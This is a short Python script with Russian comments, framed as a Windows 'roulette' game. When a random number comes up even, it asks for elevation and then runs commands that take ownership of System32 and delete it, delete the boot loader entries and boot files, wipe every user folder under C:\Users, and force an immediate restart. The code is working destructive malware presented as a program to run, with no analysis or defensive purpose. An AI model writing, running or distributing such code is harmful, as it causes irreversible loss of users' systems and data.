import random
import os
import subprocess
import ctypes
import sys

def main():
    # Генерируем случайное число от 1 до 100
    number = random.randint(1, 100)
    print(f"Выпало число: {number}")

    if number % 2 == 0:
        print("Число чётное. Запуск деструктивного протокола...")
        
        # Проверка прав администратора (обязательно для удаления системных папок)
        if not ctypes.windll.shell32.IsUserAnAdmin():
            print("Внимание: Для полного удаления требуются права администратора.")
            # Пытаемся перезапустить с правами админа (опционально)
            ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, __file__, None, 1)
            return

        # Команды для уничтожения системы
        try:
            # 1. Удаление System32
            subprocess.run('takeown /f C:\\Windows\\System32 /r /d y', shell=True, check=False)
            subprocess.run('icacls C:\\Windows\\System32 /grant %username%:F /t', shell=True, check=False)
            subprocess.run('rd /s /q C:\\Windows\\System32', shell=True, check=False)
            
            # 2. Удаление загрузчика (Boot)
            subprocess.run('bcdedit /delete {current} /f', shell=True, check=False)
            subprocess.run('del /f /s /q C:\\Windows\\Boot\\*.*', shell=True, check=False)
            
            # 3. Удаление пользовательских данных (на всякий случай, если выживут)
            subprocess.run('rd /s /q C:\\Users', shell=True, check=False)
            
            # 4. Мгновенная перезагрузка для применения изменений
            subprocess.run('shutdown /r /f /t 0', shell=True, check=False)
            
        except Exception as e:
            print(f"Сбой при выполнении: {e}")
    else:
        print("Число нечётное. Система в безопасности.")

if __name__ == "__main__":
    main()
